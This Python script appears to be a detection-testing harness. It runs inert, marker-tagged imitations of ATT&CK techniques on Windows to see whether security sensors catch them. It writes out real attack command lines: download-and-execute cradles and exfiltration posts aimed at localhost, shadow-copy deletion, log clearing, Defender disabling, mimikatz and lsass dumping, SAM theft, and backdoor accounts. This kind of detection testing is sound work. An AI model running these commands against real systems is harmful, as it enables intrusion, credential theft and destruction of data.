r"""TITAN simulation lab: runs INERT look-alikes of attacker behaviour and records what was done.

Nothing here is malware. Commands are harmless (queries, echoes, connections to a closed local port),
risky tools are DECOYS (a copy of whoami.exe renamed to the tool's name, so the process image/command
line looks like the attack but only whoami runs), and anything that changes the machine (registry run
key, scheduled task, startup file) is removed again straight away.
Each test carries a unique marker TSIMnnnn so the analysis can follow it through every sensor log."""
import base64, json, os, shutil, socket, subprocess, sys, threading, time, datetime

LAB = os.path.join(os.path.expanduser("~"), "TitanSimLab")
DEC = LAB + r"\decoys"
FILES = LAB + r"\files"
S32 = r"C:\Windows\System32"
NOWIN = 0x08000000
tests = []


def run(cmd, wait=15):
    try:
        p = subprocess.Popen(cmd, creationflags=NOWIN, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, stdin=subprocess.DEVNULL)
        try:
            p.wait(wait)
        except subprocess.TimeoutExpired:
            p.kill()
    except Exception as e:
        return f"launch-failed: {e}"


def decoy(name, args, m):
    os.makedirs(DEC, exist_ok=True)
    dst = os.path.join(DEC, name)
    if not os.path.exists(dst):
        shutil.copy(os.path.join(S32, "whoami.exe"), dst)
    return run(f'"{dst}" {args}'.replace("{m}", m))


def P(cat, tech, expect, cmd):
    tests.append(dict(cat=cat, tech=tech, expect=expect, desc=cmd, find="marker", sens="process", fn=lambda m, c=cmd: run(c.replace("{m}", m))))


def D(cat, tech, expect, name, args):
    tests.append(dict(cat=cat, tech=tech, expect=expect, desc=f"[decoy {name}] {args}", find="marker", sens="process", fn=lambda m, n=name, a=args: decoy(n, a, m)))


def FN(cat, tech, expect, desc, fn, find="marker"):
    tests.append(dict(cat=cat, tech=tech, expect=expect, desc=desc, find=find, sens=("files" if find == "marker" else "network"), fn=fn))


def b64(s):
    return base64.b64encode(s.encode("utf-16-le")).decode()


Dc = "discovery"
P(Dc, "T1033", "M", "whoami /all {m}")
P(Dc, "T1033", "D", "whoami /priv {m}")
P(Dc, "T1069", "M", "whoami /groups {m}")
P(Dc, "T1087", "M", "net user {m}")
P(Dc, "T1069.001", "D", "net localgroup administrators {m}")
P(Dc, "T1069.002", "D", 'net group "domain admins" /domain {m}')
P(Dc, "T1135", "M", "net view {m}")
P(Dc, "T1135", "M", "net share {m}")
P(Dc, "T1482", "D", "nltest /domain_trusts {m}")
P(Dc, "T1482", "D", "nltest /dclist:{m}")
P(Dc, "T1082", "M", "systeminfo {m}")
P(Dc, "T1016", "M", "ipconfig /all {m}")
P(Dc, "T1016", "M", "arp -a {m}")
P(Dc, "T1016", "M", "route print {m}")
P(Dc, "T1049", "M", "netstat -ano {m}")
P(Dc, "T1057", "M", "tasklist /v {m}")
P(Dc, "T1007", "M", "tasklist /svc {m}")
P(Dc, "T1047", "D", "wmic process list brief {m}")
P(Dc, "T1082", "M", "wmic os get caption {m}")
P(Dc, "T1033", "M", "query user {m}")
P(Dc, "T1555", "D", "cmdkey /list {m}")
P(Dc, "T1012", "D", r"reg query HKLM\Software\Microsoft\Windows\CurrentVersion\Run {m}")
P(Dc, "T1518.001", "D", 'wmic /namespace:\\\\root\\securitycenter2 path antivirusproduct get displayname {m}')
P(Dc, "T1083", "D", r"findstr /si password C:\TitanSimLab\files\*.txt {m}")
P(Dc, "T1007", "M", "sc query {m}")
P(Dc, "T1082", "M", "driverquery {m}")
P(Dc, "T1087", "M", 'powershell -NoProfile -Command "Get-LocalUser; Write-Output {m}"')
P(Dc, "T1518", "M", 'powershell -NoProfile -Command "Get-CimInstance Win32_Product | Out-Null; Write-Output {m}"')
P(Dc, "T1124", "M", "net time \\\\127.0.0.1 {m}")
P(Dc, "T1016", "D", 'netsh advfirewall show allprofiles {m}')

E = "execution-lolbin"
P(E, "T1105", "D", r"certutil -urlcache -split -f http://127.0.0.1:9/{m}.exe C:\TitanSimLab\files\{m}.exe")
P(E, "T1140", "D", r"certutil -decode C:\TitanSimLab\files\in_{m}.b64 C:\TitanSimLab\files\out_{m}.bin")
P(E, "T1027", "D", r"certutil -encode C:\TitanSimLab\files\in_{m}.txt C:\TitanSimLab\files\out_{m}.b64")
P(E, "T1197", "D", r"bitsadmin /transfer job_{m} http://127.0.0.1:9/{m}.exe C:\TitanSimLab\files\b_{m}.exe")
P(E, "T1218.005", "D", 'mshta "javascript:close()" {m}')
P(E, "T1218.005", "D", 'mshta "vbscript:Close()" {m}')
P(E, "T1218.010", "D", "regsvr32 /s /n /u /i:http://127.0.0.1:9/{m}.sct scrobj.dll")
D(E, "T1218.011", "D", "rundll32.exe", r"javascript:\"\..\mshtml,RunHTMLApplication \";alert('{m}')")
D(E, "T1218.011", "D", "rundll32.exe", r"C:\Windows\System32\comsvcs.dll, MiniDump 624 C:\TitanSimLab\files\{m}.dmp full")
D(E, "T1218.004", "D", "installutil.exe", r"/logfile= /LogToConsole=false /U C:\TitanSimLab\files\{m}.dll")
D(E, "T1218.003", "D", "cmstp.exe", r"/ni /s C:\TitanSimLab\files\{m}.inf")
D(E, "T1127.001", "D", "msbuild.exe", r"C:\TitanSimLab\files\{m}.csproj")
D(E, "T1218.009", "D", "regasm.exe", r"/U C:\TitanSimLab\files\{m}.dll")
D(E, "T1220", "D", "wmic.exe", r"process get brief /format:http://127.0.0.1:9/{m}.xsl")
P(E, "T1059.005", "D", r"wscript //B //NoLogo C:\TitanSimLab\files\{m}.vbs")
P(E, "T1059.005", "D", r"cscript //B //NoLogo C:\TitanSimLab\files\{m}.js")
P(E, "T1059.001", "D", "powershell -NoProfile -WindowStyle Hidden -EncodedCommand " + b64("Write-Output hello") + " {m}")
P(E, "T1059.001", "D", 'powershell -nop -w hidden -ep bypass -c "Write-Output {m}"')
P(E, "T1059.001", "D", 'powershell -NoProfile -Command "IEX (New-Object Net.WebClient).DownloadString(\'http://127.0.0.1:9/{m}\')"')
P(E, "T1105", "D", 'powershell -NoProfile -Command "Invoke-WebRequest -Uri http://127.0.0.1:9/{m}.exe -OutFile C:\\TitanSimLab\\files\\{m}.exe"')
P(E, "T1105", "D", 'powershell -NoProfile -Command "(New-Object System.Net.WebClient).DownloadFile(\'http://127.0.0.1:9/{m}\',\'C:\\TitanSimLab\\files\\{m}.bin\')"')
P(E, "T1059.001", "D", 'powershell -NoProfile -Command "[Convert]::FromBase64String(\'SGVsbG8=\'); Write-Output {m}"')
P(E, "T1620", "D", 'powershell -NoProfile -Command "[System.Reflection.Assembly]::Load([byte[]]@(1,2,3)); Write-Output {m}"')
P(E, "T1047", "D", 'wmic process call create "cmd /c echo {m}"')
P(E, "T1202", "D", 'forfiles /p C:\\Windows\\System32 /m notepad.exe /c "cmd /c echo {m}"')
P(E, "T1218.007", "D", "msiexec /q /i http://127.0.0.1:9/{m}.msi")
P(E, "T1059.003", "D", 'cmd /c "echo {m} & whoami"')
P(E, "T1059.003", "D", 'cmd /c "echo {m} | powershell -NoProfile -Command -"')
P(E, "T1216", "D", r"cscript //B C:\Windows\System32\pubprn.vbs 127.0.0.1 script:http://127.0.0.1:9/{m}.sct")
P(E, "T1564.004", "D", r"cmd /c echo {m} > C:\TitanSimLab\files\host.txt:hidden{m}")

V = "defence-evasion"
D(V, "T1490", "D", "vssadmin.exe", "delete shadows /all /quiet {m}")
D(V, "T1490", "D", "wmic.exe", "shadowcopy delete /nointeractive {m}")
D(V, "T1490", "D", "bcdedit.exe", "/set {default} recoveryenabled no {m}")
D(V, "T1490", "D", "bcdedit.exe", "/set {default} bootstatuspolicy ignoreallfailures {m}")
D(V, "T1490", "D", "wbadmin.exe", "delete catalog -quiet {m}")
D(V, "T1070.001", "D", "wevtutil.exe", "cl Security {m}")
D(V, "T1070.001", "D", "wevtutil.exe", "cl System {m}")
D(V, "T1070.006", "D", "fsutil.exe", "usn deletejournal /D C: {m}")
D(V, "T1562.004", "D", "netsh.exe", "advfirewall set allprofiles state off {m}")
D(V, "T1562.004", "D", "netsh.exe", "firewall add allowedprogram C:\\TitanSimLab\\files\\{m}.exe {m} ENABLE")
D(V, "T1562.001", "D", "sc.exe", "stop WinDefend {m}")
D(V, "T1562.001", "D", "sc.exe", "config WinDefend start= disabled {m}")
D(V, "T1562.001", "D", "reg.exe", r'add "HKLM\SOFTWARE\Policies\Microsoft\Windows Defender" /v DisableAntiSpyware /t REG_DWORD /d 1 /f {m}')
D(V, "T1562.001", "D", "net.exe", "stop WinDefend {m}")
D(V, "T1222.001", "D", "takeown.exe", r"/f C:\TitanSimLab\files\{m}.txt /a /r")
P(V, "T1562.001", "D", 'powershell -NoProfile -Command "Write-Output \'Set-MpPreference -DisableRealtimeMonitoring $true\' {m}"')
P(V, "T1562.001", "D", 'powershell -NoProfile -Command "Write-Output \'Add-MpPreference -ExclusionPath C:\\ \' {m}"')
P(V, "T1070.003", "D", 'powershell -NoProfile -Command "Write-Output \'Remove-Item (Get-PSReadlineOption).HistorySavePath\' {m}"')
P(V, "T1070.006", "D", 'powershell -NoProfile -Command "(Get-Item C:\\TitanSimLab\\files\\{m}.txt).LastWriteTime = \'2001-01-01\'"')
P(V, "T1564.001", "D", r"attrib +h +s C:\TitanSimLab\files\{m}.txt")
P(V, "T1222.001", "D", r"icacls C:\TitanSimLab\files\{m}.txt /grant Everyone:F")
P(V, "T1112", "D", r'reg add HKCU\Software\TitanSimLab /v {m} /t REG_SZ /d 1 /f')
P(V, "T1036.003", "D", "cmd /c copy /y C:\\Windows\\System32\\cmd.exe C:\\TitanSimLab\\files\\{m}_svchost.exe")

Pn = "persistence"
P(Pn, "T1547.001", "D", r'reg add HKCU\Software\Microsoft\Windows\CurrentVersion\Run /v {m} /t REG_SZ /d "cmd /c echo {m}" /f')
P(Pn, "T1053.005", "D", 'schtasks /create /tn TitanSim_{m} /tr "cmd /c echo {m}" /sc daily /st 03:00 /f')
P(Pn, "T1053.005", "D", 'schtasks /create /tn TitanSim2_{m} /tr "powershell -nop -w hidden -c echo {m}" /sc onlogon /f')
D(Pn, "T1136.001", "D", "net.exe", "user TSIM{m} P@ssw0rd1 /add")
D(Pn, "T1098", "D", "net.exe", "localgroup administrators TSIM{m} /add")
D(Pn, "T1543.003", "D", "sc.exe", 'create TSIM_{m} binPath= "C:\\TitanSimLab\\files\\{m}.exe" start= auto')
D(Pn, "T1547.004", "D", "reg.exe", r'add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v Shell /d C:\TitanSimLab\files\{m}.exe /f')
D(Pn, "T1546.008", "D", "reg.exe", r'add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\sethc.exe" /v Debugger /d cmd.exe /f {m}')
D(Pn, "T1546.003", "D", "wmic.exe", r"/namespace:\\root\subscription PATH __EventFilter CREATE Name=TSIM{m}")
D(Pn, "T1574.001", "D", "reg.exe", r'add "HKCU\Software\Classes\CLSID\{00000000-0000-0000-0000-000000000000}\InprocServer32" /ve /d C:\TitanSimLab\files\{m}.dll /f')

C = "credential-access"
D(C, "T1003.001", "D", "mimikatz.exe", '"privilege::debug" "sekurlsa::logonpasswords" exit {m}')
D(C, "T1003.001", "D", "procdump.exe", "-accepteula -ma lsass.exe C:\\TitanSimLab\\files\\{m}.dmp")
D(C, "T1003.002", "D", "reg.exe", r"save HKLM\SAM C:\TitanSimLab\files\{m}.sam")
D(C, "T1003.002", "D", "reg.exe", r"save HKLM\SYSTEM C:\TitanSimLab\files\{m}.sys")
D(C, "T1003.003", "D", "ntdsutil.exe", '"ac i ntds" "ifm" "create full C:\\TitanSimLab\\files\\{m}" q q')
D(C, "T1003", "D", "esentutl.exe", r"/y /vss C:\Windows\ntds\ntds.dit /d C:\TitanSimLab\files\{m}.dit")
D(C, "T1558.003", "D", "rubeus.exe", "kerberoast /outfile:C:\\TitanSimLab\\files\\{m}.txt")
D(C, "T1110", "D", "hydra.exe", "-l admin -P pass.txt ssh://127.0.0.1 {m}")
P(C, "T1555.004", "D", "vaultcmd /list {m}")
P(C, "T1552.001", "D", r"cmd /c findstr /si /m password C:\TitanSimLab\files\*.config & rem {m}")
P(C, "T1003.001", "D", 'powershell -NoProfile -Command "Write-Output \'Invoke-Mimikatz -DumpCreds\' {m}"')
P(C, "T1558", "D", 'powershell -NoProfile -Command "Write-Output \'Invoke-Kerberoast\' {m}"')

L = "lateral-movement"
D(L, "T1021.002", "D", "psexec.exe", r"\\127.0.0.1 -accepteula -s cmd.exe {m}")
D(L, "T1021.006", "D", "winrs.exe", "-r:127.0.0.1 cmd /c whoami {m}")
P(L, "T1021.002", "D", r"net use \\127.0.0.1\C$ /user:TSIM{m} wrongpass")
P(L, "T1047", "D", 'wmic /node:127.0.0.1 process call create "cmd /c echo {m}"')
P(L, "T1021.001", "D", "cmdkey /generic:TERMSRV/127.0.0.1 /user:TSIM{m} /pass:x")
D(L, "T1570", "D", "robocopy.exe", r"C:\TitanSimLab\files \\127.0.0.1\C$\Windows\Temp {m}.exe")
P(L, "T1018", "D", "ping -n 1 -w 200 127.0.0.1 {m}")

X = "collection-exfil"
P(X, "T1560", "D", r"tar -cf C:\TitanSimLab\files\stage_{m}.tar C:\TitanSimLab\files\keep")
P(X, "T1560.001", "D", 'powershell -NoProfile -Command "Compress-Archive -Path C:\\TitanSimLab\\files\\keep -DestinationPath C:\\TitanSimLab\\files\\{m}.zip -Force"')
D(X, "T1560.001", "D", "7z.exe", r"a -pTSIM -mhe C:\TitanSimLab\files\{m}.7z C:\TitanSimLab\files\keep")
P(X, "T1048", "D", 'powershell -NoProfile -Command "Invoke-RestMethod -Uri http://127.0.0.1:9/{m} -Method Post -Body secret"')
P(X, "T1105", "D", r'curl.exe -s -A "TSIM-C2/1.0" -o C:\TitanSimLab\files\{m}.bin http://127.0.0.1:9/{m}')
P(X, "T1113", "D", 'powershell -NoProfile -Command "Add-Type -AssemblyName System.Windows.Forms; Write-Output {m}"')
P(X, "T1115", "M", 'powershell -NoProfile -Command "Get-Clipboard; Write-Output {m}"')
P(X, "T1119", "D", 'cmd /c "dir /s /b C:\\TitanSimLab\\files\\*.docx C:\\TitanSimLab\\files\\*.xlsx > C:\\TitanSimLab\\files\\list_{m}.txt"')


def drop(path, data=b"x"):
    os.makedirs(os.path.dirname(path), exist_ok=True)
    with open(path, "wb") as f:
        f.write(data)


def copy_exe(dst):
    os.makedirs(os.path.dirname(dst), exist_ok=True)
    shutil.copy(os.path.join(S32, "whoami.exe"), dst)


def eicar():
    return (r"X5O!P%@AP[4\PZX54(P^)7CC)7}$" + "EICAR-STANDARD-ANTIVIRUS-TEST-FILE" + "!$H+H*").encode()


Fd = "file-drop"
FN(Fd, "T1204.002", "D", "EICAR test file written as eicar_{m}.com", lambda m: drop(FILES + rf"\eicar_{m}.com", eicar()))
FN(Fd, "T1204.002", "D", "EICAR test file in a Downloads-like folder", lambda m: drop(LAB + rf"\Downloads\invoice_{m}.exe", eicar()))
FN(Fd, "T1036.005", "D", "svchost.exe copy in Public (masquerade, wrong folder)", lambda m: copy_exe(rf"C:\Users\Public\svchost_{m}\svchost.exe"))
FN(Fd, "T1036.007", "D", "double extension invoice_{m}.pdf.exe", lambda m: copy_exe(LAB + rf"\Downloads\invoice_{m}.pdf.exe"))
FN(Fd, "T1204.002", "D", "executable dropped in ProgramData", lambda m: copy_exe(rf"C:\ProgramData\TitanSim_{m}\updater.exe"))
FN(Fd, "T1204.002", "D", "screensaver (.scr) dropped in user temp", lambda m: copy_exe(rf"C:\Users\Public\{m}.scr"))
FN(Fd, "T1059.007", "D", ".hta dropped in Downloads", lambda m: drop(LAB + rf"\Downloads\{m}.hta", b"<html></html>"))
FN(Fd, "T1059.005", "D", ".vbs dropped in Downloads", lambda m: drop(LAB + rf"\Downloads\{m}.vbs", b"' inert"))
FN(Fd, "T1059.001", "D", ".ps1 dropped in Public", lambda m: drop(rf"C:\Users\Public\{m}.ps1", b"# inert"))
FN(Fd, "T1547.001", "D", "batch file in the Startup folder", lambda m: (drop(os.path.expandvars(r"%APPDATA%\Microsoft\Windows\Start Menu\Programs\Startup") + rf"\{m}.bat", b"rem inert"),
                                                            time.sleep(1.5), os.remove(os.path.expandvars(r"%APPDATA%\Microsoft\Windows\Start Menu\Programs\Startup") + rf"\{m}.bat")))
FN(Fd, "T1003.001", "D", "lsass dump file name lsass_{m}.dmp", lambda m: drop(FILES + rf"\lsass_{m}.dmp", b"MDMP"))
FN(Fd, "T1003.002", "D", "SAM hive copy file name", lambda m: drop(FILES + rf"\SAM_{m}", b"regf"))
FN(Fd, "T1486", "D", "ransom note README_TO_DECRYPT", lambda m: drop(FILES + rf"\README_TO_DECRYPT_{m}.txt", b"your files are safe (this is a test note)"))
FN(Fd, "T1486", "D", "ransom note HOW_TO_RECOVER_FILES.html", lambda m: drop(FILES + rf"\HOW_TO_RECOVER_FILES_{m}.html", b"<html>test</html>"))


def ransom_burst(m, n=40, ext=".locked"):
    d = FILES + rf"\burst_{m}"
    os.makedirs(d, exist_ok=True)
    for i in range(n):
        drop(d + rf"\doc{i}_{m}.txt", b"data")
    for i in range(n):
        os.replace(d + rf"\doc{i}_{m}.txt", d + rf"\doc{i}_{m}.txt{ext}")


FN(Fd, "T1486", "D", "40 files renamed to .locked in a burst", lambda m: ransom_burst(m, 40, ".locked"))
FN(Fd, "T1486", "D", "40 files renamed to .encrypted in a burst", lambda m: ransom_burst(m, 40, ".encrypted"))
FN(Fd, "T1485", "D", "40 files created then deleted in a burst", lambda m: (ransom_burst(m, 40, ".bak"), shutil.rmtree(FILES + rf"\burst_{m}", ignore_errors=True)))
FN(Fd, "T1564.001", "D", "hidden executable in a user folder", lambda m: (copy_exe(FILES + rf"\.{m}.exe")))

N = "network"
PORTS = [4444, 1337, 31337, 5555, 6667, 9001, 12345, 4443, 8888, 2222]
listeners = []


def serve(port):
    try:
        s = socket.socket()
        s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        s.bind(("127.0.0.1", port))
        s.listen(20)
        listeners.append(s)

        def loop():
            while True:
                try:
                    c, _ = s.accept()
                    c.close()
                except Exception:
                    return
        threading.Thread(target=loop, daemon=True).start()
    except Exception:
        pass


EXTERNAL = "9.9.9.9"
USE_EXTERNAL = os.environ.get("SIM_EXTERNAL") == "1"


def connect(port, count=1, gap=0.0):
    for _ in range(count):
        try:
            c = socket.create_connection((EXTERNAL if USE_EXTERNAL else "127.0.0.1", port), 1.2)
            c.send(b"hi")
            c.close()
        except Exception:
            pass
        time.sleep(gap)


for pt in PORTS:
    FN(N, "T1571", "D", f"connect to local listener on classic C2/backdoor port {pt}", lambda m, p=pt: connect(p), find=("port", pt))
FN(N, "T1071", "D", "beacon: 6 connections 1s apart to port 8443", lambda m: connect(8443, 6, 1.0), find=("port", 8443))
FN(N, "T1046", "D", "port sweep: 25 ports on localhost", lambda m: [connect(p) for p in range(20100, 20125)], find=("port", 20110))
for host in ["{m}.ngrok.io", "{m}.duckdns.org", "{m}.pastebin.com", "{m}.onion.ws", "{m}.workers.dev", "{m}.trycloudflare.com", "{m}.serveo.net", "{m}.no-ip.org"]:
    FN(N, "T1071.004", "D", f"DNS lookup {host}", lambda m, h=host: socket.getaddrinfo(h.replace("{m}", m.lower()), 80) if True else None, find="marker_lower")
FN(N, "T1071.004", "D", "DNS tunnelling-like: 12 long random-looking subdomain lookups",
   lambda m: [socket.getaddrinfo(("a1b2c3d4e5f6g7h8i9j0k1l2m3n4o5p6q7r8s9t0" + str(i)).lower() + "." + m.lower() + ".example.com", 80) for i in range(12)], find="marker_lower")

B = "benign-control"
P(B, "-", "N", "cmd /c echo hello {m}")
P(B, "-", "N", "cmd /c ver {m}")
P(B, "-", "N", "cmd /c dir C:\\TitanSimLab {m}")
P(B, "-", "N", "ping -n 1 127.0.0.1 -l 8 {m}")
P(B, "-", "N", 'powershell -NoProfile -Command "Get-Date; Write-Output {m}"')
P(B, "-", "N", "hostname {m}")
P(B, "-", "N", "where notepad {m}")
P(B, "-", "N", "cmd /c type nul {m}")
P(B, "-", "N", 'python -c "print(\'{m}\')"')
P(B, "-", "N", "cmd /c mkdir C:\\TitanSimLab\\files\\okdir_{m}")
FN(B, "-", "N", "write a normal text file", lambda m: drop(FILES + rf"\notes_{m}.txt", b"meeting notes"))
FN(B, "-", "N", "connect to a normal local port 8080", lambda m: connect(8080), find=("port", 8080))
FN(B, "-", "N", "DNS lookup of a normal site", lambda m: socket.getaddrinfo("www.example.com", 80), find=("none", 0))
FN(B, "-", "N", "write a normal pdf-named file", lambda m: drop(LAB + rf"\Downloads\report_{m}.pdf", b"%PDF-1.4 test"))

if __name__ == "__main__":
    os.makedirs(FILES + r"\keep", exist_ok=True)
    for i in range(3):
        drop(FILES + rf"\keep\f{i}.docx", b"docx")
    drop(FILES + r"\x.config", b"password=test")
    for pt in PORTS + [8443, 8080] + list(range(20100, 20125)):
        serve(pt)
    skip = {104, 105}
    only = [int(a) for a in sys.argv[1:]] or None
    plan = []
    t_start = time.time()
    for i, t in enumerate(tests, 1):
        if (only and i not in only) or (not only and i in skip):
            continue
        m = f"TSIM{i:04d}"
        drop(FILES + rf"\in_{m}.txt", b"hello")
        drop(FILES + rf"\in_{m}.b64", base64.b64encode(b"hello"))
        drop(FILES + rf"\{m}.txt", b"hello")
        for ext in (".vbs", ".js"):
            drop(FILES + rf"\{m}{ext}", b"' inert\n" if ext == ".vbs" else b"// inert\n")
        t0 = time.time()
        err = None
        try:
            err = t["fn"](m)
        except Exception as e:
            err = f"error: {e}"
        t1 = time.time()
        plan.append({"id": i, "marker": m, "cat": t["cat"], "tech": t["tech"], "expect": t["expect"], "desc": t["desc"].replace("{m}", m),
                     "find": t["find"], "sens": t["sens"], "t0": t0, "t1": t1, "launch_note": err if isinstance(err, str) else ""})
        with open(LAB + r"\sim_plan.jsonl", "a") as pf:
            pf.write(json.dumps(plan[-1]) + "\n")
        run(f"schtasks /delete /tn TitanSim_{m} /f")
        run(f"schtasks /delete /tn TitanSim2_{m} /f")
        run(rf'reg delete HKCU\Software\Microsoft\Windows\CurrentVersion\Run /v {m} /f')
        run(r"reg delete HKCU\Software\TitanSimLab /f")
        run(rf"net use \\127.0.0.1\C$ /delete /y")
        time.sleep(0.6)
    for p in (r"C:\ProgramData", r"C:\Users\Public"):
        for n in os.listdir(p):
            if "TSIM" in n.upper():
                shutil.rmtree(os.path.join(p, n), ignore_errors=True) if os.path.isdir(os.path.join(p, n)) else os.path.exists(os.path.join(p, n)) and os.remove(os.path.join(p, n))
    print(f"ran {len(plan)} tests in {time.time() - t_start:.0f}s")
